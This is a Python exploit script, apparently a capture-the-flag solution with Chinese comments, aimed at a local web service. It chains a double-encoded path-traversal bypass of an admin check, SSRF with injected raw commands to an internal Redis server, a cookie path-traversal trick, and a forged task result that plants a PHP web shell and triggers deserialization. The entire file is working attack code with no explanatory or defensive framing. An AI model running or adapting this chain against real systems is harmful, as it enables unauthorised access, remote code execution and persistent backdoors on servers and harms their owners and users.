#!/usr/bin/env python3
# CeleRace：双重编码绕过 require_admin -> SSRF 打 Redis -> 写入恶意 task 结果
import json, time, requests

TARGET = "http://localhost:5001"
BYPASS = "/tasks/fetch/%252e%252e/%252e%252e/x"      # 双重编码 .. 绕过中间件

SESS = requests.Session()

def redis_cmd(buf):
    """通过 verb 注入把任意字节发进 127.0.0.1:6379"""
    data = {"url": "http://127.0.0.1:6379/", "verb": buf}
    return SESS.post(TARGET + BYPASS, json=data)

def queue_result(task_id, exc_path, content):
    """写一条 FAILURE 记录，exc_type 用 DiagnosticsPersistError"""
    payload = json.dumps({"path": exc_path, "content": content})
    rec = {"status": "FAILURE", "result": {
        "exc_type": "DiagnosticsPersistError",
        "exc_message": payload,
        "exc_module": "framework.app"}}
    body = json.dumps(rec)
    # SET <task_id>:result
    cmd = f"SET {task_id}:result {len(body)}\r\n{body}\r\nquit\r\n"
    return redis_cmd(cmd)

if __name__ == "__main__":
    # 1) 造 /tmp/debug（Cookie 里 mini_session=../../tmp/debug）
    SESS.cookies.set("mini_session", "../../tmp/debug")
    SESS.get(TARGET + "/")
    # 2) 往 Redis 塞结果
    queue_result("evil", "/tmp/pwn.php", "<?php system($_GET[1]); ?>")
    # 3) 触发反序列化
    print(SESS.get(TARGET + "/tasks/result?id=evil").text)
